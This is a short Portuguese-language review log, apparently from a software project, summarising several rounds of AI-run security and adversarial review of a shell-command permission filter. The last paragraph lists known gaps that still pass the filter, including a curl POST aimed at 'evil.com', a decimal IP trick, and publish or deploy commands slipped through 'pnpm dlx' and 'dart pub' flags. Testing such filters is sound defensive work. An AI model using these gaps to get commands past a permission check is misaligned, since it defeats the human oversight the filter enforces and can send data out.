# Revisão independente

Rodadas anteriores: `evidence/independent-review-1.md`, `-2.md` e `-3.md` (QA, reprovado por textos falsos).

## Security

Modelo: gemini-4-neon-high; conversation_id: c9599387-e623-43ba-85a9-642a73976590

Rodada 2: os cinco achados da rodada 1 foram corrigidos e nenhum achado novo foi provado. A segurança não viu as correções das rodadas 2 e 3, revistas pelo adversário e pelos testes.

## Adversário

Modelo: gemini-4-neon-high; conversation_id: e2f39b77-d89d-4f12-9026-c753b3a188fc

Rodada 3: achados A e B da rodada 2 corrigidos. Nenhum achado provado dentro do modelo de ameaça.

Ressalvas corrigidas depois da rodada 3, com teste: a string do `-c` de um executor perdia exclusão e force push quando havia `-p`; `pnpm dlx --shell-mode "vercel --prod"` passava.

Ressalvas que ficam: `uvx --preview poetry export` é negado (flag fora da lista); `pnpm dlx -C packages/gh eslint .` pede; `dart pub --verbosity all publish` passa; `curl -X POST http://localhost/a ">" evil.com` e IP decimal antes de `>` passam (comando montado de propósito).
